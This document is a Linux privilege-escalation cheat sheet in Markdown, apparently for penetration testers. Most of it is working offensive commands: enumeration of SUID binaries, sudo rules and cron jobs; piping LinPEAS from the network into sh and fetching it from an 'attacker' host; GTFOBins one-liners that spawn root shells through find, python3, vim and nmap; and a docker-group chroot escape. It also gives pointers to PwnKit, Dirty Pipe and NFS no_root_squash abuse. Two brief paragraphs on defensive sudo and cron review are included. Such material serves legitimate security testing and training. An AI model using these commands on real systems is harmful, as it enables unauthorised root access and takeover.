# Linux Privilege Escalation Workflows

## Workflow 1: Manual Enumeration

### System Information
```bash
# OS and kernel version
uname -a
cat /etc/os-release
cat /proc/version

# Check for writable paths
find / -writable -type d 2>/dev/null
find / -writable -type f 2>/dev/null

# Network info
ip a
ss -tlnp
netstat -tulpn
```

### SUID/SGID Binaries
```bash
# Find SUID binaries
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null

# Cross-reference with GTFOBins
# https://gtfobins.github.io/
```

### Sudo Configuration
```bash
sudo -l
# Check for:
# - (ALL) NOPASSWD: /usr/bin/vim
# - (ALL) NOPASSWD: /usr/bin/find
# - (ALL) NOPASSWD: /usr/bin/python3
# - Wildcard entries: /usr/bin/rsync *
```

### Cron Jobs
```bash
cat /etc/crontab
ls -la /etc/cron.*
crontab -l
# Monitor processes for hidden cron
# Use pspy to see processes running as root
```

### Capabilities
```bash
getcap -r / 2>/dev/null
# Interesting capabilities:
# cap_setuid - python3, perl, ruby
# cap_dac_override - any binary
# cap_net_raw - tcpdump
```

## Workflow 2: Automated Enumeration

### LinPEAS
```bash
# Download and run
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh

# Or transfer and run
wget http://attacker/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh -a 2>&1 | tee linpeas_output.txt
```

### Linux Exploit Suggester
```bash
wget https://raw.githubusercontent.com/mzet-/linux-exploit-suggester/master/linux-exploit-suggester.sh
chmod +x linux-exploit-suggester.sh
./linux-exploit-suggester.sh
```

## Workflow 3: Common Exploitation

### SUID Binary Exploitation (GTFOBins)
```bash
# /usr/bin/find with SUID
find . -exec /bin/sh -p \; -quit

# /usr/bin/python3 with SUID
python3 -c 'import os; os.execl("/bin/sh", "sh", "-p")'

# /usr/bin/vim with SUID
vim -c ':!sh'

# /usr/bin/nmap with SUID (old versions)
nmap --interactive
!sh
```

### Defensive review of sudo policy

Audit who can run privileged commands and which files influence those commands. Review sudo configuration with `visudo -c`, confirm ownership and write permissions, and remove grants that exceed the operator's role. Use configuration checks and audit logs to verify the correction.

### PwnKit (CVE-2021-4034)
```bash
# Check if vulnerable
pkexec --version
# Vulnerable: polkit < 0.120

# Multiple public exploits available
# Usage: compile and run - instant root
```

### Dirty Pipe (CVE-2022-0847)
```bash
# Check kernel version
uname -r
# Vulnerable: 5.8 <= kernel < 5.16.11, 5.15.25, 5.10.102

# Exploit overwrites read-only files via pipe splice
```

## Workflow 4: Advanced Techniques

### Docker Escape (if user is in docker group)
```bash
# Check group membership
id
# If in docker group:
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

### NFS Root Squashing Bypass
```bash
# Check NFS exports
showmount -e target
cat /etc/exports
# If no_root_squash is set:
# Mount share, create SUID binary, execute on target
```

### Defensive review of cron search paths

Verify that privileged jobs invoke executables by absolute path and that their search directories and scripts cannot be written by unprivileged users. Use deployment records and file integrity checks to confirm ownership changes.
